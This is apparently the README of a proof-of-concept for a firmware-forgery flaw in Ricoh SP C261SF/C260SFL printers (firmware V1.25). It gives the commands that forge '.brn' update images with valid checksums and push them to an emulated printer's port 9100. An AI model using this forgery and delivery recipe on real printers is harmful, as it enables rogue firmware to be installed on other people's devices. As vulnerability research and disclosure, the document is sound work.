# PoC — B07-24 Ricoh SP C261SF/C260SFL, firmware V1.25

All commands are run from the report directory. Nothing here was executed against
physical hardware or any live device: the target is always an emulated printer.

| file | purpose |
|---|---|
| `brn_tool.py` | parse / verify / extract / forge `.brn` images (stdlib only) |
| `disasm.py` | capstone listing helper (`disasm.py <image.bin> <base_hex> <start_hex:length_hex> ...`) |
| `fullsystem/run_poc.sh` | boot the unmodified firmware in QEMU and push streams to the guest's TCP port 9100 |
| `fullsystem/run_poc.py`, `nic.py`, `irq.py`, `threads.py` | VM driver (derived from `../emulation_evidence/`), network bridge, IRQ/timer injection, thread snapshot |
| `fullsystem/board.c`, `build.sh`, `extract.py` | TCG peripheral model and the image splitter (copied from `../emulation_evidence/`) |
| `fullsystem/flash_diff.py` | compare the saved emulated flash with the vendor image |
| `emu_update_firmware.py`, `run_unicorn.sh` | function-level Unicorn emulation of the vendor update path |
| `make_shots.py` | render the report screenshots from real evidence files |
| `evidence/` | captured output of the runs described in README.md |

## 1. Image format and forged stream

```sh
python3 poc/brn_tool.py info   V1.25/1.25.brn
python3 poc/brn_tool.py extract V1.25/1.25.brn <dir>            # <dir>/main.bin, <dir>/loader.bin
python3 poc/brn_tool.py mkpayload payload.bin
python3 poc/brn_tool.py forge B_forged.bin --data payload.bin --target 0xF8000000 --id 0xAA --sum ok
python3 poc/brn_tool.py forge A_bad_checksum.bin --data payload.bin --target 0xF8000000 --id 0xAA --sum bad
```

## 2. Full-system QEMU (about 3 minutes, one VM, loopback-only network)

```sh
bash poc/fullsystem/run_poc.sh <base> downloads/batch_07/ricoh/259237.zip 26-forged 0xF8000000 "B_forged:30"
bash poc/fullsystem/run_poc.sh <base> downloads/batch_07/ricoh/259237.zip 25-poc     0xF8000000 "A_bad_checksum:12,B_forged:30"
```

`<base>` must not exist or must be empty. Results: `<base>/out/trials/<tag>/uart.log` (guest console),
`poc.log` (what the host sent), `dma.log` (flash DMA), `<base>/_work/state.bin` (emulated flash after the run).

```sh
python3 poc/fullsystem/flash_diff.py V1.25/1.25.brn <base>/_work/state.bin
```

A rejected stream parks the job thread for about 60 s ("wait for FW download timeout"); an accepted
stream parks it until power cycle, so one forged stream per boot is processed.

## 3. Unicorn (seconds)

```sh
bash poc/run_unicorn.sh <dir>/main.bin V1.25/1.25.brn <out>      # 4 streams, transcripts in <out>/*.log
```

## 4. Screenshots

`poc/make_shots.py` needs the scratch layout used while the report was written (`_work/images/main.bin`,
`_work/trial3_bad_sum_ok`, `_work/trial4_forged_ok`, `_work/unicorn`); the exact text of every screenshot
is kept in `poc/evidence/shots_text/`.
